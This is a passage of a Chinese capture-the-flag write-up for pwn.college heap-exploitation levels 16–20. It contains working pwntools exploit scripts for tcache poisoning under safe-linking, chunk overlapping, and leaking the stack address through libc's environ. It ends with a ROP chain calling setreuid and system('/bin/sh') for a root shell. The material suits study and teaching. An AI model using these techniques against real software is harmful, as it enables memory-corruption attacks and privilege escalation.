p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"malloc 1 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"free 0")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"free 1")

p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"scanf 1")
p.sendline(p64(next_mem_to_write))
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"malloc 1 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"malloc 0 32")

p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"malloc 2 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"free 2")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"puts 2")

p.recvuntil(b"Data: ")
en_secret = u64(p.recv(8))
secret = heap_base_addr >> 12 ^ en_secret
secret = 0x437f30 >> 12 ^ secret
print("secret:", hex(secret))
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"send_flag")
p.recvuntil(b"Secret: ")
p.sendline(p64(secret)+p8(0x0)*8)
p.interactive()
```

#### level16.1

改secret的地址即可。

#### level17.0

由于开启了safe-linking，所以按照之前的思路：通过`malloc`出`ret_address`的地址，然后再`scanf`将`win`函数的地址写入，最后`quit`，这个思路行不通。首先第一点`ret_address`是无法进行`malloc`的，因为地址没对齐，结尾不为0。其次，`malloc`出`rbp`的地址，再覆盖`rbp`和`ret_address`也是行不通的，因为这种情况下，`chunk_size`会变成`canary`，而canary是一个极大的数，所以malloc会失败（因为malloc前会有一个`malloc_usable_size()`检测，不可能`malloc`出canary大小的chunk）。

注意`[leak]`中栈的地址，它实际上是一个ptr，并且puts也会访问这个ptr中保存地址，以打印数据。

那么，如果我们申请到`ptr[0]`的TCACHE BIN，然后再`scanf`这个chunk，修改其中的数据为`canary`的地址，那么相应的就是修改`ptr[0]`所保存的地址。请看：

```apache
pwndbg> tele rsp+0x30
00:0000│-110 0x7ffd62e302c0 —▸ 0x7ffd62e303c8 ◂— 0xcf40c6b6d8f04200
01:0008│-108 0x7ffd62e302c8 ◂— 0x0
02:0010│-100 0x7ffd62e302d0 —▸ 0x5749ff0632f0 ◂— 0x7ff8167cf2a3
03:0018│-0f8 0x7ffd62e302d8 —▸ 0x7ffd62e302c0 —▸ 0x7ffd62e303c8 ◂— 0xcf40c6b6d8f04200
```

`0x7ffd62e302c0`是`&ptr[0]`，什么都没做的情况下，它所存储的值应当为TCACHE BIN的值，也就是heap的地址，即`ptr[0]=&heap`。但是，当我们通过修改BIN的`next`为`ptr[0]`并把它`malloc`出来，那么使得`ptr[3]`中保存着`ptr[0]`的地址，即`ptr[3]=&ptr[0]`然后我们通过`scanf`向`ptr[0]`中写入数据`canary`的地址。这样就使得`ptr[0]=&canary`，通过`puts(ptr[0])`时，即可将canary泄露出来。达成上述情形

那么进一步想一下，既然可以形成利用`ptr[3]`写`ptr[0]`的情况，那么我们可以把这里的`&canary`换成`&ret`，然后直接`scanf 0`写入`win_Addr`。

先通过写`next`使得`ptr[3]`指向`ptr[0]`，再通过`scanf`写`ptr[3]`中保存的地址`ptr[0]`，使得原`ptr[0]`由指向`heap`区变为指向`ret_addr`，然后通过scanf写`ptr[0]`中保存的地址`ret_addr`覆盖为`win_addr`。

思路如上，exp如下：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level17.0")
p.recvuntil(b"[LEAK] The local stack address of your allocations is at: ")
alloc_stack = p.recv(14)
alloc_stack = int(alloc_stack, 16)
p.recvuntil(b"[LEAK] The address of main is at: ")
main_addr = p.recv(14)
main_addr = int(main_addr, 16)
ret_addr = alloc_stack + 0x118
win_addr = main_addr - 0x1b1b + 0x1a00

# get heap_base_address
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"malloc 0 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"malloc 1 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"free 0")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"puts 0")
p.recvuntil(b"Data: ")
en_next_mem = u64(p.recvline().strip(b"\n").ljust(8, b"\x00"))
print("en_next: ", hex(en_next_mem))
heap_base_addr = en_next_mem << 12

# overwrite ret
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"free 1")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"scanf 1")
p.recvuntil(b"Index: ")
p.sendline(p64(alloc_stack ^ (heap_base_addr >> 12)))

p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"malloc 2 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"malloc 3 32")                                  # ptr[3]现在保存着&ptr[0], 此时ptr[0]为chunk在heap的地址
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"scanf 3")
p.recvuntil(b"Index: ")
p.sendline(p64(ret_addr))                                   # 修改ptr[0]的值为ret_addr
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"scanf 0")
p.recvuntil(b"Index: ")
p.sendline(p64(win_addr))                                   # 修改ret_addr为win_addr
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/quit):")
p.sendline(b"quit")

p.interactive()
```

#### level17.1

改偏移

#### level18.0

exp不用改，还是level13.0的exp。safe-linking不影响我们在栈上构造fake chunk。

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level18.0")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"stack_scanf")
p.sendline(b"a"*48+ p64(0x101) + p64(0x101))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"stack_free")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"malloc 0 248")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"scanf 0")
p.sendlineafter(b"Index: ", b"a"*256)
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"send_flag")
p.sendlineafter(b"Secret: ", b"a"*16)
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"quit")
p.interactive()

p.interactive()
```

#### level19.0

`free`操作后，会使得`ptr[]`置0。这里发现每次malloc时，会指定`read/write`能够操作的size，这里正好是16个字节。因此能够控制下一个chunk header中的PrevSize，Size和**user_data** 。

```arduino
ptr[v6] = malloc(size);
nbytes[v6] = size + 16;
```

> **Chunk Overlapping**，具体可见[Chunk Extend and Overlapping - CTF Wiki](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/chunk-extend-overlapping/)
>
> 在`ptmalloc`中，获取下一chunk块地址的操作如下：
>
> ```c
> /* Ptr to next physical malloc_chunk. */
> #define next_chunk(p) ((mchunkptr)(((char *) (p)) + chunksize(p)))
> ```
>
> 即使用当前块指针加上当前块大小。
>
> 在`ptmalloc`中，获取前一chunk块信息的操作如下：
>
> ```c
> /* Size of the chunk below P.  Only valid if prev_inuse (P).  */
> #define prev_size(p) ((p)->mchunk_prev_size)
>
> /* Ptr to previous physical malloc_chunk.  Only valid if prev_inuse (P).  */
> #define prev_chunk(p) ((mchunkptr)(((char *) (p)) - prev_size(p)))
> ```
>
> 即通过`malloc_chunk->prev_size`获取前一chunk块大小，然后使用当前块指针减去前一块大小。
>
> 在`ptmalloc`中，判断当前chunk是否是use状态的操作如下：
>
> ```c
> #define inuse(p)
>  ((((mchunkptr)(((char *) (p)) + chunksize(p)))->mchunk_size) & PREV_INUSE)
> ```
>
> 即查看下一chunk的`prev_inuse`域。

当然这里仅是对内存复用的理解，具体可分析：

```dns
0x00000000: [ Chunk A 的 prev_size ]  // 0（前一个 chunk 在使用，此字段无效）
0x00000008: [ Chunk A 的 size      ]  // 0x41（56+8=64=0x40，PREV_INUSE=1 → 0x41）
0x00000010: [ Chunk A 的用户数据   ]  // 56 字节（实际占用 0x10~0x47）
0x00000048: [ Chunk B 的 prev_size ]  // 位于 A 的用户数据末尾（0x40~0x47）
0x00000050: [ Chunk B 的 size      ]  // 0x41（假设 B 空闲）
0x00000058: [ Chunk B 的 fd/bk     ]  // 空闲时用于链表指针
```

Chunk A的用户数据的最后8个字节存储着Chunk B的`prev_size`，因此这里可多写`16`字节能够覆盖Chunk B的用户数据前8个字节，而这8个字节在free后正好是`next`字段。

思路是：先`malloc`三个chunk，然后`free`后两个，但是需要先`free`第三个再`free`第二个，因为第二个chunk和第一个chunk相邻，这样我们才能通过`safe_read`覆盖BIN的`next`。

覆盖`next`字段使其为第一个chunk的地址（注意safe-linking），因为我们没有将其`free`，所以后续可以通过`safe_write`将flag输出。

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level19.0")

# get heap_base_address
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"malloc 0 32")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"free 0")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"malloc 0 32")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"safe_write 0")
p.recvuntil(b"Index: ")
p.recvline()
p.recvline()
en_next_mem = u64(p.recv(5).ljust(8,b"\x00"))
print("en_next: ", hex(en_next_mem))
heap_base_addr = en_next_mem << 12

p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"malloc 1 632")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"malloc 2 632")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"malloc 3 632")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"free 3")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"free 2")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"safe_read 1")
p.recvuntil(b"Index: ")

p.send(b"a"*0x278 + p64(0x278) + p64((heap_base_addr >> 12) ^ (heap_base_addr + 0x8e0)))
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"malloc 2 632")

p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"read_flag")
p.recvuntil(b"[*] Function (malloc/free/read_flag/safe_write/safe_read/quit): ")
p.sendline(b"safe_write 1")
p.interactive()
```

#### level19.1

去掉一个`p.recvline()`，修改malloc的大小，记住一个TCACHE BIN的包含CHUNK的user_data大小范围为[16(i+1) - 8 + 1, 16(i + 2) - 8], {i=1,2,…63}

#### level20.0

这题的api有：`[*] Function (malloc/free/safe_write/safe_read/quit):`

我们依然可以任意写chunk，但是这题没有相应的flag api和win函数，因此需要进行ROP。

需要泄露heap基地址，使得我们能够通过写`next`段到任意地址。需要泄露stack地址，使得我们将`next`段覆盖为main返回地址存储在栈上的地址，然后构造ROP链拿到shell。

heap基地址的泄露前面已经做过了，关于stack地址的泄露有一个技巧：通过 **`environ` 环境变量泄露栈地址。**

> `environ`是 `glibc` 定义的全局变量（类型为 `char **`），存储了程序所有环境变量的指针数组的地址。环境变量（如 `PATH`、`USER` 等）位于 **栈空间的高地址区域**，因此 `environ` 的值本质上是 **栈上的一个地址**。

关于`environ`变量的地址：

```pgsql
pwndbg> p &environ
$1 = (<data variable, no debug info> *) 0x7513efb90200 <environ>
pwndbg> vmmap 0x7513efb90200
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
             Start                End Perm     Size Offset File
    0x7513efb88000     0x7513efb8a000 rw-p     2000 218000 /challenge/lib/libc.so.6
►   0x7513efb8a000     0x7513efb99000 rw-p     f000      0 [anon_7513efb8a] +0x6200
    0x7513efb99000     0x7513efb9b000 r--p     2000      0 /challenge/lib/ld-linux-x86-64.so.2
```

**libc中有一个environ变量存储了stack地址；因此，得知libc基址也就等于得知了stack地址**

```x86asm
pwndbg> p &environ
$1 = (<data variable, no debug info> *) 0x760378a50200 <environ>
pwndbg> vmmap 0x760378a50200
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
             Start                End Perm     Size Offset File
    0x760378a48000     0x760378a4a000 rw-p     2000 218000 /challenge/lib/libc.so.6
►   0x760378a4a000     0x760378a59000 rw-p     f000      0 [anon_760378a4a] +0x6200
    0x760378a59000     0x760378a5b000 r--p     2000      0 /challenge/lib/ld-linux-x86-64.so.2
pwndbg> vmmap
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
             Start                End Perm     Size Offset File
    0x56629bc53000     0x56629bc54000 r--p     1000      0 /challenge/babyheap_level20.0
    0x56629bc54000     0x56629bc56000 r-xp     2000   1000 /challenge/babyheap_level20.0
    0x56629bc56000     0x56629bc57000 r--p     1000   3000 /challenge/babyheap_level20.0
    0x56629bc57000     0x56629bc58000 r--p     1000   3000 /challenge/babyheap_level20.0
    0x56629bc58000     0x56629bc59000 rw-p     1000   4000 /challenge/babyheap_level20.0
    0x56629bc59000     0x56629bc5a000 rw-p     1000   6000 /challenge/babyheap_level20.0
    0x56629bc5a000     0x56629bc5b000 rw-p     1000   7000 /challenge/babyheap_level20.0
    0x56629c446000     0x56629c467000 rw-p    21000      0 [heap]
    0x76037882c000     0x76037882f000 rw-p     3000      0 [anon_76037882c]
    0x76037882f000     0x760378857000 r--p    28000      0 /challenge/lib/libc.so.6
    0x760378857000     0x7603789ec000 r-xp   195000  28000 /challenge/lib/libc.so.6
    0x7603789ec000     0x760378a44000 r--p    58000 1bd000 /challenge/lib/libc.so.6
    0x760378a44000     0x760378a48000 r--p     4000 214000 /challenge/lib/libc.so.6
    0x760378a48000     0x760378a4a000 rw-p     2000 218000 /challenge/lib/libc.so.6
    0x760378a4a000     0x760378a59000 rw-p     f000      0 [anon_760378a4a]
    0x760378a59000     0x760378a5b000 r--p     2000      0 /challenge/lib/ld-linux-x86-64.so.2
    0x760378a5b000     0x760378a85000 r-xp    2a000   2000 /challenge/lib/ld-linux-x86-64.so.2
    0x760378a85000     0x760378a90000 r--p     b000  2c000 /challenge/lib/ld-linux-x86-64.so.2
    0x760378a91000     0x760378a93000 r--p     2000  37000 /challenge/lib/ld-linux-x86-64.so.2
    0x760378a93000     0x760378a95000 rw-p     2000  39000 /challenge/lib/ld-linux-x86-64.so.2
    0x7ffcd6feb000     0x7ffcd700c000 rw-p    21000      0 [stack]
    0x7ffcd70d3000     0x7ffcd70d7000 r--p     4000      0 [vvar]
    0x7ffcd70d7000     0x7ffcd70d9000 r-xp     2000      0 [vdso]
0xffffffffff600000 0xffffffffff601000 --xp     1000      0 [vsyscall]
pwndbg> p/x 0x760378a50200-0x76037882f000
$2 = 0x221200
```

利用`libc_base_addr`拿到environ变量的地址。然后再通过写next，拿到`stack_addr`。

拿到`stack_addr`后根据偏移算出`ret_addr`。最后构造ROP链，将其通过`safe_read`写入其中。最后quit即可拿到Shell

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level20.0")
libc = ELF("/challenge/lib/libc.so.6")

def malloc(idx,size):
    p.recvuntil(b"[*] Function (malloc/free/safe_write/safe_read/quit): ")
    p.sendline(b"malloc")
    p.recvuntil(b"Index: ")
    p.sendline(str(idx).encode())
    p.recvuntil(b"Size: ")
    p.sendline(str(size).encode())

def free(idx):
    p.recvuntil(b"[*] Function (malloc/free/safe_write/safe_read/quit): ")
    p.sendline(b"free")
    p.recvuntil(b"Index: ")
    p.sendline(str(idx).encode())

def safe_write(idx):
    p.recvuntil(b"[*] Function (malloc/free/safe_write/safe_read/quit): ")
    p.sendline(b"safe_write")
    p.recvuntil(b"Index: ")
    p.sendline(str(idx).encode())

def safe_read(idx,content):
    p.recvuntil(b"[*] Function (malloc/free/safe_write/safe_read/quit): ")
    p.sendline(b"safe_read")
    p.recvuntil(b"Index: ")
    p.sendline(str(idx).encode())
    sleep(0.1)
    p.send(content)

# get heap_base_address
malloc(0, 0x20)
free(0)
malloc(0, 0x20)
safe_write(0)
p.recvline()
p.recvline()
en_next_mem = u64(p.recv(5).ljust(8,b'\x00'))
print("en_next: ", hex(en_next_mem))
heap_base_addr = en_next_mem << 12

# get libc_base_address
malloc(0, 0x38)
malloc(1, 0x38)
malloc(2, 0x38)
free(2)
free(1)
# 注意这里在heap区找到偏移0x358处存储着libc上的地址，但是无法直接将偏移设置为0x358，因为safe-linking的原因，地址末尾必须为0
# 同时，也不能为0x350。因为每次malloc时会将key清空，此时清空的就是libc上的地址。
# 因此，这里采用0x340
safe_read(0, b'a'*0x38 + p64(0x41) + p64((heap_base_addr >> 12) ^ (heap_base_addr + 0x340)))
malloc(1, 0x38)
malloc(3, 0x38)     # 3->leak_libc
safe_read(3,b'a'*0x18)
safe_write(3)
p.recvline()
p.recvline()
p.recv(0x18)
libc_base = u64(p.recv(6).ljust(8,b'\x00')) - 0x21a6a0
print("libc_base_addr:",hex(libc_base))

# get stack_address
environ_addr = libc_base + 0x221200
malloc(0, 0x38)
malloc(1, 0x38)
malloc(2, 0x38)
free(2)
free(1)
safe_read(0, b'a'*0x38 + p64(0x41) + p64((heap_base_addr >> 12) ^ environ_addr))
malloc(1, 0x38)
malloc(3, 0x38)     # 3->environ
safe_write(3)
p.recvline()
p.recvline()
stack_addr = u64(p.recv(6).ljust(8,b'\x00'))
print("stack_addr:",hex(stack_addr))
ret_addr = stack_addr-0x120
print("ret_addr:",hex(ret_addr))

# for overwriting ret_addr
malloc(0, 0x38)
malloc(1, 0x38)
malloc(2, 0x38)
free(2)
free(1)
safe_read(0, b'a'*0x38 + p64(0x41) + p64((heap_base_addr >> 12) ^ (ret_addr - 0x8)))
malloc(1, 0x38)
malloc(3, 0x38)     # 3->ret_addr

# ROP chain
libc.address = libc_base
sys_addr = libc.symbols['system']
binsh_addr = next(libc.search(b'/bin/sh'))
setreuid_addr = libc.symbols['setreuid']
print("setreuid_addr", hex(setreuid_addr))
print("binsh_addr", hex(binsh_addr))
rop = ROP(libc)
ruid = 0    # 其实只需要ruid为0就能够拿到root shell
euid = 0
# rop.raw(rop.ret)
rop.raw(rop.rdi)
rop.raw(ruid)
rop.raw(rop.rsi)
rop.raw(euid)
rop.raw(setreuid_addr)
rop.raw(rop.rdi)
rop.raw(binsh_addr)
rop.raw(sys_addr)

# overwrite
safe_read(3, p64(0xdeadbeef) + rop.chain())
p.recvuntil(b"[*] Function (malloc/free/safe_write/safe_read/quit): ")
p.sendline(b'quit')
p.interactive()
```

#### level20.1

改下heap区的libc泄露偏移即可。还有删下`p.recvline()`

**Dynamic Allocator Misuse 完结撒花~**
